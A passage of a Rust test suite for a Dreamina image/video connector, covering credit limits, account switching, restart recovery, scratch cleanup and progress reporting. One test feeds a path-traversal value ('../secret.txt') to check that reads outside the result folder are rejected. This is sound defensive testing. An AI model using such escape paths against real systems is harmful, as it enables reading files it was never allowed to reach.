    // which clears project, prices, and drafts.
    *cli.account_name.lock().unwrap() = "bob".into();
    let status = dreamina.status().await;
    assert!(status["spaceMismatch"].as_str().is_some_and(|mismatch| mismatch.contains("another account")), "{status}");
    let creates = inner.steps().iter().filter(|s| *s == "node create").count();
    let other = dreamina.price(("image", "seedream_4.5", "a different prompt"), &json!({ "aspectRatio": "16:9", "resolution": "2K" }), Vec::new(), &[]).await;
    assert_eq!(other.unwrap_err().code.as_deref(), Some("MEDIA_PAYER_CHANGED"));
    assert_eq!(inner.steps().iter().filter(|s| *s == "node create").count(), creates, "nothing is placed for another account");
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let quotes_before = inner.steps().iter().filter(|s| *s == "node quote").count();
    dreamina.price(("image", "seedream_4.5", ""), &opts, Vec::new(), &[]).await.unwrap();
    let quotes_after = inner.steps().iter().filter(|s| *s == "node quote").count();
    assert_eq!(quotes_after, quotes_before + 1, "account switch must invalidate cached prices");
    assert_eq!(value_of(&inner.last_of("node create"), "--project-id"), "project-2", "account switch must create a new canvas");

    // Disconnect clears project and prices too.
    dreamina.set(&json!({ "connected": false })).await.unwrap();
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    dreamina.price(("image", "seedream_4.5", ""), &opts, Vec::new(), &[]).await.unwrap();
    assert_eq!(value_of(&inner.last_of("node create"), "--project-id"), "project-3", "disconnect must clear saved canvas");
}

#[tokio::test]
async fn result_reader_rejects_escaped_paths_and_oversize_files_before_node_delete() {
    let dir = tempfile::tempdir().unwrap();
    let result_dir = dir.path().join("result");
    std::fs::create_dir_all(&result_dir).unwrap();
    let outside = dir.path().join("secret.txt");
    std::fs::write(&outside, b"top-secret").unwrap();
    let io = mixdog_rt::testing::tokens().durability_io;

    let escaped = read_result_bounded(io, result_dir.clone(), result_dir.join("../secret.txt"), 1024).await.unwrap_err();
    assert!(escaped.message.contains("outside"), "{}", escaped.message);

    let big = result_dir.join("big.png");
    std::fs::write(&big, vec![7u8; 64]).unwrap();
    let oversize = read_result_bounded(io, result_dir.clone(), big, 32).await.unwrap_err();
    assert_eq!(oversize.code.as_deref(), Some("MEDIA_RESULT_TOO_LARGE"));

    // End-to-end: a download reporting an outside path fails BEFORE deleting the canvas node.
    struct BadPathCli {
        inner: Arc<FakeCli>,
        bad_path: PathBuf,
    }
    #[async_trait]
    impl DreaminaCli for BadPathCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["resource".to_owned(), "download".to_owned()]) {
                self.inner.calls.lock().unwrap().push(args);
                return ok(json!({ "path": self.bad_path.to_string_lossy(), "contentType": "image/png" }));
            }
            self.inner.run(args, timeout, cancel).await
        }
    }
    let work_dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let cli = Arc::new(BadPathCli { inner: inner.clone(), bad_path: outside });
    let dreamina = stationary(cli, work_dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let failure = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "2K" })).await.unwrap_err();
    assert!(failure.message.contains("outside"), "{}", failure.message);
    assert!(deleted_nodes(&inner).is_empty(), "canvas node must stay when download validation fails");
}

#[tokio::test]
async fn status_reports_live_reconnect_needed_and_balance_error() {
    struct FlakyStatusCli {
        inner: Arc<FakeCli>,
        installed: AtomicBool,
        account_fails: AtomicBool,
    }
    #[async_trait]
    impl DreaminaCli for FlakyStatusCli {
        async fn installed(&self) -> bool {
            self.installed.load(Ordering::SeqCst)
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.installed.store(true, Ordering::SeqCst);
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if self.account_fails.load(Ordering::SeqCst) && args.starts_with(&["auth".to_owned(), "account".to_owned()]) {
                return CliReply {
                    exit: 1,
                    timed_out: false,
                    body: json!({ "ok": false, "error": { "message": "Balance API rate limited" } }),
                    output: String::new(),
                };
            }
            self.inner.run(args, timeout, cancel).await
        }
    }
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let cli = Arc::new(FlakyStatusCli { inner: inner.clone(), installed: AtomicBool::new(true), account_fails: AtomicBool::new(false) });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();

    // Balance read failure is surfaced in accountError while staying connected.
    cli.account_fails.store(true, Ordering::SeqCst);
    let s = dreamina.status().await;
    assert_eq!(s["connected"], true);
    assert!(s["accountError"].as_str().is_some_and(|m| m.contains("Balance API rate limited")), "{s}");

    // Signed out externally -> connected: false, needsReconnect: true.
    cli.account_fails.store(false, Ordering::SeqCst);
    inner.signed_in.store(false, Ordering::SeqCst);
    let s = dreamina.status().await;
    assert_eq!((s["connected"].as_bool(), s["needsReconnect"].as_bool()), (Some(false), Some(true)));
    assert_eq!(s["error"].as_str(), Some("Dreamina needs you to sign in again. Reconnect it in Extensions → Connectors."));

    // Missing CLI -> connected: false, installed: false, needsReconnect: true.
    cli.installed.store(false, Ordering::SeqCst);
    let s = dreamina.status().await;
    assert_eq!((s["connected"].as_bool(), s["installed"].as_bool(), s["needsReconnect"].as_bool()), (Some(false), Some(false), Some(true)));

    // Connecting without the CLI installs the global edition's, then signs in: the code to enter is shown.
    let s = dreamina.set(&json!({ "connected": true })).await.unwrap();
    assert_eq!(*inner.installed.lock().unwrap(), vec![(UPDATE_COMMANDS[0].0.to_owned(), UPDATE_COMMANDS[0].1.to_owned())]);
    assert_eq!(s["installed"], true);
    assert!(s["signIn"]["code"].as_str().is_some_and(|code| !code.is_empty()), "{s}");
}

#[tokio::test]
async fn promotion_over_credit_limit_fails_as_media_credit_limit_and_succeeds_after_raising_limit() {
    struct CeilingCli {
        inner: Arc<FakeCli>,
        report_cost: AtomicBool,
    }
    #[async_trait]
    impl DreaminaCli for CeilingCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["node".to_owned(), "promote".to_owned()]) {
                let ceiling = value_of(&args, "--credit-ceiling").parse::<i64>().unwrap_or(0);
                if self.inner.price > ceiling {
                    self.inner.calls.lock().unwrap().push(args);
                    let mut error = json!({
                        "code": 10,
                        "message": "This operation does not have the required approval.",
                        "diagnostics": [{
                            "detail": "The quoted maximum credit cost exceeds the approved ceiling; this invocation has not submitted generation."
                        }]
                    });
                    if self.report_cost.load(Ordering::SeqCst) {
                        error["details"] = json!({ "totalMaxCredits": self.inner.price });
                    }
                    return CliReply { exit: 10, timed_out: false, body: json!({ "ok": false, "error": error }), output: String::new() };
                }
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(455);
    let cli = Arc::new(CeilingCli { inner: inner.clone(), report_cost: AtomicBool::new(false) });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let draft = json!({ "projectId": "project-1", "nodeId": "node_draft", "resolutions": ["1080p", "4k"] });
    let source = [clip("video", "video/mp4", Some(json!({ "dreaminaDraft": draft, "durationSeconds": 5 })))];

    // Live repro: CLI omits the quoted cost; failure still reports MEDIA_CREDIT_LIMIT with limit and remedy.
    let err = generate(&dreamina, ("video", EDIT_PROMOTE), json!({ "resolution": "1080p" }), Vec::new(), &source).await.unwrap_err();
    assert_eq!(err.code.as_deref(), Some("MEDIA_CREDIT_LIMIT"));
    assert_eq!(
        err.message,
        "This promotion costs more than the limit of 100 credits per generation. Nothing was spent. Raise the limit in Extensions → Connectors → Dreamina."
    );
    assert!(deleted_nodes(&inner).is_empty(), "the draft node stays on the canvas so retry can promote it");

    // When the CLI reports the quoted cost, the message includes both cost and limit.
    cli.report_cost.store(true, Ordering::SeqCst);
    let err = generate(&dreamina, ("video", EDIT_PROMOTE), json!({ "resolution": "1080p" }), Vec::new(), &source).await.unwrap_err();
    assert_eq!(err.code.as_deref(), Some("MEDIA_CREDIT_LIMIT"));
    assert_eq!(
        err.message,
        "This promotion costs up to 455 credits, above the limit of 100 credits per generation. Nothing was spent. Raise the limit in Extensions → Connectors → Dreamina."
    );

    // Raising the limit lets retrying the same promotion succeed.
    dreamina.set(&json!({ "creditLimit": 500 })).await.unwrap();
    let promoted = generate(&dreamina, ("video", EDIT_PROMOTE), json!({ "resolution": "1080p" }), Vec::new(), &source).await.unwrap();
    assert_eq!((promoted.outputs.len(), promoted.credits), (1, Some(455)));
}

#[tokio::test]
async fn every_rework_over_credit_limit_fails_as_media_credit_limit_and_cleans_up_source_node() {
    #[derive(Clone, Copy)]
    enum Mode {
        Exit10NoCost,
        Exit10WithTextCost,
        OkItemRefusal,
        OtherExit10,
    }
    struct ReworkRefusalCli {
        inner: Arc<FakeCli>,
        mode: Mutex<Mode>,
    }
    #[async_trait]
    impl DreaminaCli for ReworkRefusalCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            let is_rework =
                matches!(args.iter().map(String::as_str).collect::<Vec<_>>().as_slice(), ["node", "upscale" | "cutout" | "interpolate" | "depth-capture", ..]);
            if is_rework {
                let mode = *self.mode.lock().unwrap();
                let ceiling = value_of(&args, "--credit-ceiling").parse::<i64>().unwrap_or(0);
                if self.inner.price > ceiling {
                    self.inner.calls.lock().unwrap().push(args.clone());
                    return match mode {
                        Mode::Exit10NoCost => CliReply {
                            exit: 10,
                            timed_out: false,
                            body: json!({
                                "ok": false,
                                "error": {
                                    "code": 10,
                                    "message": "This operation does not have the required approval.",
                                    "diagnostics": [{
                                        "detail": "The quoted maximum credit cost exceeds the approved ceiling; this invocation has not submitted generation."
                                    }]
                                }
                            }),
                            output: String::new(),
                        },
                        Mode::Exit10WithTextCost => CliReply {
                            exit: 10,
                            timed_out: false,
                            body: json!({
                                "ok": false,
                                "error": {
                                    "code": 10,
                                    "message": "This operation does not have the required approval.",
                                    "diagnostics": [{
                                        "detail": "The quoted maximum credit cost (220) exceeds the approved ceiling (100); this invocation has not submitted generation."
                                    }]
                                }
                            }),
                            output: String::new(),
                        },
                        Mode::OkItemRefusal => ok(json!({
                            "items": [{
                                "sourceNodeId": value_of(&args, "--node-id"),
                                "state": "failed",
                                "maxCredits": self.inner.price,
                                "error": {
                                    "message": "The quoted maximum credit cost exceeds the approved ceiling; this invocation has not submitted generation."
                                }
                            }]
                        })),
                        Mode::OtherExit10 => CliReply {
                            exit: 10,
                            timed_out: false,
                            body: json!({
                                "ok": false,
                                "error": {
                                    "code": 10,
                                    "message": "This operation does not have the required approval.",
                                    "diagnostics": [{ "detail": "An approval token is required." }]
                                }
                            }),
                            output: String::new(),
                        },
                    };
                }
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(220);
    let cli = Arc::new(ReworkRefusalCli { inner: inner.clone(), mode: Mutex::new(Mode::Exit10NoCost) });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let picture = finished_image().await;
    let video = [clip("video", "video/mp4", None)];

    let cases: [(&str, &str, Value, bool); 5] = [
        ("image", EDIT_UPSCALE, json!({ "resolution": "4K" }), true),
        ("image", EDIT_CUTOUT, json!({}), true),
        ("video", EDIT_UPSCALE, json!({ "resolution": "4K" }), false),
        ("video", EDIT_INTERPOLATE, json!({ "fps": 60 }), false),
        ("video", EDIT_DEPTH, json!({ "resolution": "720p" }), false),
    ];

    for (kind, model, options, is_image) in cases {
        let deleted_before = deleted_nodes(&inner).len();
        let err = if is_image {
            generate(&dreamina, (kind, model), options, vec![picture.clone()], &[]).await.unwrap_err()
        } else {
            generate(&dreamina, (kind, model), options, Vec::new(), &video).await.unwrap_err()
        };
        assert_eq!(err.code.as_deref(), Some("MEDIA_CREDIT_LIMIT"), "{kind}/{model}");
        assert_eq!(
            err.message,
            "This rework costs more than the limit of 100 credits per generation. Nothing was spent. Raise the limit in Extensions → Connectors → Dreamina.",
            "{kind}/{model}"
        );
        assert_eq!(deleted_nodes(&inner).len(), deleted_before + 1, "source node discarded for {kind}/{model}");
    }

    // Text-reported cost and ok:true item refusal both extract the cost and fail as MEDIA_CREDIT_LIMIT.
    for mode in [Mode::Exit10WithTextCost, Mode::OkItemRefusal] {
        *cli.mode.lock().unwrap() = mode;
        let err = generate(&dreamina, ("image", EDIT_UPSCALE), json!({ "resolution": "4K" }), vec![picture.clone()], &[]).await.unwrap_err();
        assert_eq!(err.code.as_deref(), Some("MEDIA_CREDIT_LIMIT"));
        assert_eq!(
            err.message,
            "This rework costs up to 220 credits, above the limit of 100 credits per generation. Nothing was spent. Raise the limit in Extensions → Connectors → Dreamina."
        );
    }

    // An unrelated exit-10 approval failure stays MEDIA_UPSTREAM_FAILED.
    *cli.mode.lock().unwrap() = Mode::OtherExit10;
    let err = generate(&dreamina, ("image", EDIT_UPSCALE), json!({ "resolution": "4K" }), vec![picture], &[]).await.unwrap_err();
    assert_eq!(err.code.as_deref(), Some("MEDIA_UPSTREAM_FAILED"));
}

#[tokio::test]
async fn video_reworks_preserve_source_clip_duration_seconds() {
    let (_dir, _cli, dreamina) = connected(8).await;
    let timed = [clip("video", "video/mp4", Some(json!({ "durationSeconds": 7.5 })))];
    for (model, options) in
        [(EDIT_UPSCALE, json!({ "resolution": "4K" })), (EDIT_INTERPOLATE, json!({ "fps": 60 })), (EDIT_DEPTH, json!({ "resolution": "720p" }))]
    {
        let media = generate(&dreamina, ("video", model), options, Vec::new(), &timed).await.unwrap();
        assert_eq!(media.outputs[0].duration_seconds, Some(7.5), "{model} must preserve source durationSeconds");
    }

    let untimed = [clip("video", "video/mp4", None)];
    let media = generate(&dreamina, ("video", EDIT_UPSCALE), json!({ "resolution": "4K" }), Vec::new(), &untimed).await.unwrap();
    assert_eq!(media.outputs[0].duration_seconds, None);
}

/// Minimal `MediaGenerator` wiring `MediaJobs` directly to `Dreamina` so lifecycle tests exercise both layers together.
struct DreaminaTestGenerator {
    dreamina: Arc<Dreamina>,
    price_calls: std::sync::atomic::AtomicUsize,
}

impl DreaminaTestGenerator {
    fn new(dreamina: Arc<Dreamina>) -> Arc<Self> {
        Arc::new(Self { dreamina, price_calls: std::sync::atomic::AtomicUsize::new(0) })
    }
}

#[async_trait]
impl MediaGenerator for DreaminaTestGenerator {
    async fn resolve(&self, lane: &str, kind: &str, model: &str) -> Result<ResolvedMedia, MediaFailure> {
        let max_references = if kind == "video" { 0 } else { 6 };
        Ok(ResolvedMedia {
            kind: kind.to_owned(),
            lane: lane.to_owned(),
            model: model.to_owned(),
            max_references,
            request_model: None,
            controls: json!({
                "maxReferences": max_references,
                "maxVideoReferences": 1,
                "aspectRatio": ["1:1", "16:9", "9:16"],
                "resolution": ["1K", "2K", "4K", "1080p"],
                "background": ["auto", "transparent"],
            }),
        })
    }

    async fn generate(&self, req: GenerationRequest) -> Result<GeneratedMedia, MediaFailure> {
        let refs = References::new(req.references, req.resolved.max_references);
        let prepared = refs
            .prepare(&Target {
                endpoint: "cli://dreamina-canvas/resource/upload",
                account: DREAMINA_LANE,
                model: &req.resolved.model,
                operation: "image-generation",
            })
            .await
            .map_err(|e| MediaFailure::new(e.message, e.code.as_deref().unwrap_or("MEDIA_REFERENCE_UNAVAILABLE")))?;
        self.dreamina
            .generate(DreaminaRequest {
                kind: &req.resolved.kind,
                model: &req.resolved.model,
                prompt: &req.prompt,
                options: &req.options,
                references: prepared,
                clips: req.clips,
                cancel: &req.cancel,
                progress: req.progress.as_ref(),
            })
            .await
    }

    async fn payer(&self, _lane: &str, _account: &str) -> String {
        self.dreamina.payer().await
    }

    async fn price(&self, req: PriceRequest) -> Result<Option<i64>, MediaFailure> {
        self.price_calls.fetch_add(1, Ordering::SeqCst);
        let refs = References::new(req.references, req.resolved.max_references);
        let prepared = refs
            .prepare(&Target {
                endpoint: "cli://dreamina-canvas/resource/upload",
                account: DREAMINA_LANE,
                model: &req.resolved.model,
                operation: "image-generation",
            })
            .await
            .map_err(|e| MediaFailure::new(e.message, e.code.as_deref().unwrap_or("MEDIA_REFERENCE_UNAVAILABLE")))?;
        self.dreamina.price((&req.resolved.kind, &req.resolved.model, &req.prompt), &req.options, prepared, &req.clips).await.map(Some)
    }

    async fn lanes(&self) -> Value {
        json!([])
    }
}

async fn settle_job(jobs: &MediaJobs, id: &str) -> Value {
    let mut updates = jobs.subscribe();
    tokio::time::timeout(Duration::from_secs(10), async {
        loop {
            let snap = jobs.get(id).unwrap();
            if snap["status"] != "running" && snap["status"] != "queued" {
                return snap;
            }
            if let Ok(JobEvent::Changed(next)) = updates.recv().await
                && next["id"] == id
                && next["status"] != "running"
                && next["status"] != "queued"
            {
                return next;
            }
        }
    })
    .await
    .expect("job settled")
}

/// Fix 1: A submitted Dreamina run is persisted on disk when submitted; restarting `MediaJobs` + `Dreamina`
/// picks it up again and saves its result, or reports that it was charged and where the result lives when the
/// provider no longer has it.
#[tokio::test]
async fn submitted_run_survives_restart_and_resumes_or_reports_canvas_location() {
    struct HoldWaitCli {
        inner: Arc<FakeCli>,
        wait_started: Arc<tokio::sync::Notify>,
        release_wait: Arc<tokio::sync::Notify>,
        fail_wait: AtomicBool,
    }
    #[async_trait]
    impl DreaminaCli for HoldWaitCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
                self.wait_started.notify_one();
                if self.fail_wait.load(Ordering::SeqCst) {
                    self.inner.calls.lock().unwrap().push(args);
                    return ok(json!({ "state": "unknown", "resources": [], "submission": { "state": "absent", "resubmittable": true } }));
                }
                self.release_wait.notified().await;
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(12);
    let wait_started = Arc::new(tokio::sync::Notify::new());
    let release_wait = Arc::new(tokio::sync::Notify::new());
    let cli = Arc::new(HoldWaitCli {
        inner: inner.clone(),
        wait_started: wait_started.clone(),
        release_wait: release_wait.clone(),
        fail_wait: AtomicBool::new(false),
    });
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let jobs = MediaJobs::new(store.clone(), DreaminaTestGenerator::new(dreamina.clone()), Some(4));

    let started = jobs
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "a ceramic teapot",
            "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }))
        .await
        .unwrap();
    let job_id = started["id"].as_str().unwrap().to_owned();
    wait_started.notified().await;

    // While waiting on Dreamina, the submission identity is persisted on disk and the snapshot marks submitted: true.
    let saved_subs = dreamina.pending_submissions().await;
    let sub = saved_subs.get(&job_id).expect("submission persisted on disk before wait completes");
    assert_eq!(sub.project_id, "project-1");
    assert_eq!(sub.canvas_url, "https://dreamina.example/canvas");
    assert!(!sub.submit_id.is_empty() && !sub.node_id.is_empty());
    assert_eq!(jobs.get(&job_id).unwrap()["submitted"], json!(true));

    // Simulate an app restart by creating a fresh MediaStore, Dreamina, and MediaJobs over the same data_dir
    // (dropping the old instances without finishing the first run).
    let restarted_cli = FakeCli::new(12);
    let restarted_dreamina = stationary(restarted_cli.clone(), dir.path(), io);
    let restarted_store = Arc::new(MediaStore::new(dir.path(), io));
    let restarted_jobs = MediaJobs::new(restarted_store.clone(), DreaminaTestGenerator::new(restarted_dreamina.clone()), Some(4));
    let resumed = restarted_jobs.get(&job_id).expect("restarted MediaJobs must pick up persisted submitted job");
    assert_eq!(resumed["recovered"], json!(true));
    assert_eq!(resumed["submitted"], json!(true));

    let settled = settle_job(&restarted_jobs, &job_id).await;
    assert_eq!(settled["status"], "done", "resumed job must finish and save its result: {settled}");
    let asset_id = settled["assetId"].as_str().expect("resumed job saved an asset");
    assert!(restarted_store.find_asset_by_job_or_id(asset_id).unwrap().is_some());
    assert!(restarted_cli.steps().contains(&"operation wait".to_owned()), "resumed run observed the existing submit id");
    assert!(!restarted_cli.steps().contains(&"node run".to_owned()), "resumed run must not submit or charge a second time");
    assert!(restarted_dreamina.pending_submissions().await.is_empty(), "persisted submission cleared once saved");

    // Second restart scenario: Dreamina holds no record of the run and says it could be submitted again -> the tile
    // says so with the canvas location, nothing is sent again, and its record stays.
    let dir2 = tempfile::tempdir().unwrap();
    let inner2 = FakeCli::new(12);
    let wait_started2 = Arc::new(tokio::sync::Notify::new());
    let release_wait2 = Arc::new(tokio::sync::Notify::new());
    let cli2 = Arc::new(HoldWaitCli { inner: inner2, wait_started: wait_started2.clone(), release_wait: release_wait2, fail_wait: AtomicBool::new(false) });
    let d2 = stationary(cli2, dir2.path(), io);
    d2.set(&json!({ "connected": true })).await.unwrap();
    let s2 = Arc::new(MediaStore::new(dir2.path(), io));
    let j2 = MediaJobs::new(s2, DreaminaTestGenerator::new(d2), Some(4));
    let started2 = j2
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "a glass lantern",
            "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }))
        .await
        .unwrap();
    let job_id2 = started2["id"].as_str().unwrap().to_owned();
    wait_started2.notified().await;
    let sub2 = read_submissions(&dir2.path().join("media")).get(&job_id2).cloned().unwrap();

    let missing_cli = Arc::new(HoldWaitCli {
        inner: FakeCli::new(12),
        wait_started: Arc::new(tokio::sync::Notify::new()),
        release_wait: Arc::new(tokio::sync::Notify::new()),
        fail_wait: AtomicBool::new(true),
    });
    let d2_restarted = stationary(missing_cli, dir2.path(), io);
    let s2_restarted = Arc::new(MediaStore::new(dir2.path(), io));
    let j2_restarted = MediaJobs::new(s2_restarted, DreaminaTestGenerator::new(d2_restarted), Some(4));
    let lost = settle_job(&j2_restarted, &job_id2).await;
    assert_eq!(lost["status"], "failed", "{lost}");
    assert_eq!(lost["recovered"], json!(true), "{lost}");
    assert_eq!(lost["errorCode"], MEDIA_ALREADY_SUBMITTED, "{lost}");
    let msg = lost["error"].as_str().unwrap();
    assert!(msg.contains("charged"), "must tell the user the run was charged: {msg}");
    assert!(
        msg.contains("https://dreamina.example/canvas") && msg.contains(&sub2.project_id) && msg.contains(&sub2.node_id),
        "must name where the result is: {msg}"
    );
    assert!(read_submissions(&dir2.path().join("media")).contains_key(&job_id2), "a run Dreamina holds no record of keeps its record");
}

/// Fix 2: Orphaned `<data>/media/dreamina/<uuid>` folders from killed runs are removed on startup without
/// touching active runs, and aborting an in-flight run removes its scratch folder on drop.
#[tokio::test]
async fn orphan_scratch_folders_are_swept_on_startup_and_drop_cleans_aborted_run() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let scratch_root = dir.path().join("media").join("dreamina");
    let orphan = scratch_root.join("deadbeefdeadbeefdeadbeefdeadbeef");
    std::fs::create_dir_all(&orphan).unwrap();
    std::fs::write(orphan.join("reference-1.png"), b"leftover").unwrap();

    let cli = FakeCli::new(6);
    let dreamina = stationary(cli, dir.path(), io);
    dreamina.status().await;
    assert!(!orphan.exists(), "startup sweep must remove orphaned scratch directories");

    // Aborting a run mid-flight removes its per-run scratch directory via ScratchGuard::drop.
    struct BlockOnUpload {
        inner: Arc<FakeCli>,
        uploaded: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for BlockOnUpload {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["resource".to_owned(), "upload".to_owned()]) {
                self.uploaded.notify_one();
                std::future::pending::<()>().await;
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let uploaded = Arc::new(tokio::sync::Notify::new());
    let blocking = Arc::new(BlockOnUpload { inner: FakeCli::new(6), uploaded: uploaded.clone() });
    let dreamina2 = stationary(blocking, dir.path(), io);
    dreamina2.set(&json!({ "connected": true })).await.unwrap();
    let picture = finished_image().await;
    let task = tokio::spawn({
        let dreamina2 = dreamina2.clone();
        async move {
            let _ = generate(&dreamina2, ("image", "seedream_4.5"), json!({ "aspectRatio": "1:1", "resolution": "2K" }), vec![picture], &[]).await;
        }
    });
    uploaded.notified().await;
    let active_dirs: Vec<_> = std::fs::read_dir(&scratch_root).unwrap().flatten().collect();
    assert_eq!(active_dirs.len(), 1, "active run staged its reference in a scratch dir");
    // Sweeping while the run is active must NOT remove its scratch dir.
    dreamina2.sweep_scratch().await;
    assert!(active_dirs[0].path().exists(), "active scratch dir must not be swept while running");

    task.abort();
    let _ = task.await;
    tokio::time::timeout(mixdog_testkit::HANG_LIMIT, async {
        while active_dirs[0].path().exists() {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("aborted run's scratch dir cleaned up on drop");
}

/// Fix 3: `operation wait` forwards real provider progress when reported, and emits no fake progress numbers
/// (staying at 0 / indeterminate) when the provider reports nothing across generate, rework, and promotion.
#[tokio::test(start_paused = true)]
async fn wait_forwards_provider_progress_and_stays_indeterminate_when_silent() {
    // Unit-check progress parser shapes.
    assert_eq!(operation_progress(&CliReply { exit: 20, body: json!({ "ok": false, "data": { "progress": 0.35 } }), ..Default::default() }), Some(0.35));
    assert_eq!(operation_progress(&CliReply { exit: 20, body: json!({ "ok": false, "data": { "progress": 25.0 } }), ..Default::default() }), Some(0.25));
    assert_eq!(operation_progress(&CliReply { exit: 20, body: json!({ "ok": false, "data": { "progress": 42.5 } }), ..Default::default() }), Some(0.425));
    assert_eq!(operation_progress(&CliReply { exit: 20, body: json!({ "ok": false, "data": { "progress": 1.0 } }), ..Default::default() }), Some(0.99));
    assert_eq!(operation_progress(&CliReply { exit: 20, body: json!({ "ok": false, "data": { "progress": 1 } }), ..Default::default() }), Some(0.01));
    assert_eq!(
        operation_progress(&CliReply { exit: 20, body: json!({ "ok": false, "error": { "data": { "percent": 62 } } }), ..Default::default() }),
        Some(0.62)
    );
    assert_eq!(
        operation_progress(&CliReply { exit: 20, body: json!({ "ok": false, "data": { "operation": { "progress": "80%" } } }), ..Default::default() }),
        Some(0.8)
    );
    assert_eq!(operation_progress(&CliReply { exit: 20, body: json!({ "ok": false, "data": { "progress": 0 } }), ..Default::default() }), None);
    assert_eq!(operation_progress(&CliReply { exit: 20, body: json!({ "ok": false, "error": { "message": "still running" } }), ..Default::default() }), None);

    struct ProgressWaitCli {
        inner: Arc<FakeCli>,
        wait_replies: Mutex<std::collections::VecDeque<CliReply>>,
    }
    #[async_trait]
    impl DreaminaCli for ProgressWaitCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["operation".to_owned(), "wait".to_owned()])
                && let Some(reply) = self.wait_replies.lock().unwrap().pop_front()
            {
                self.inner.calls.lock().unwrap().push(args);
                return reply;
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let cli = Arc::new(ProgressWaitCli {
        inner: inner.clone(),
        wait_replies: Mutex::new(std::collections::VecDeque::from([
            CliReply { exit: 20, timed_out: false, body: json!({ "ok": false, "data": { "progress": 25 } }), output: String::new() },
            CliReply { exit: 20, timed_out: false, body: json!({ "ok": false, "data": { "progress": 70 } }), output: String::new() },
        ])),
    });
    let dreamina = stationary(cli, dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();

    let seen = Arc::new(Mutex::new(Vec::<f64>::new()));
    let cancel = CancellationToken::new();
    let seen_cb = seen.clone();
    dreamina
        .generate(DreaminaRequest {
            kind: "image",
            model: "seedream_4.5",
            prompt: "a lighthouse",
            options: &json!({ "aspectRatio": "1:1", "resolution": "2K" }),
            references: Vec::new(),
            clips: Vec::new(),
            cancel: &cancel,
            progress: &move |p| seen_cb.lock().unwrap().push(p),
        })
        .await
        .unwrap();
    assert_eq!(*seen.lock().unwrap(), vec![0.25, 0.7], "provider progress forwarded without fake 0.05/0.1");

    // When the provider reports no progress, generate, rework, and promotion must emit ZERO progress events.
    let (_d2, _c2, silent) = connected(6).await;
    let silent_seen = Arc::new(Mutex::new(Vec::<f64>::new()));
    let record = |sink: &Arc<Mutex<Vec<f64>>>| {
        let sink = sink.clone();
        move |p: f64| sink.lock().unwrap().push(p)
    };
    silent
        .generate(DreaminaRequest {
            kind: "image",
            model: "seedream_4.5",
            prompt: "silent node",
            options: &json!({ "aspectRatio": "1:1", "resolution": "2K" }),
            references: Vec::new(),
            clips: Vec::new(),
            cancel: &cancel,
            progress: &record(&silent_seen),
        })
        .await
        .unwrap();
    let picture = finished_image().await;
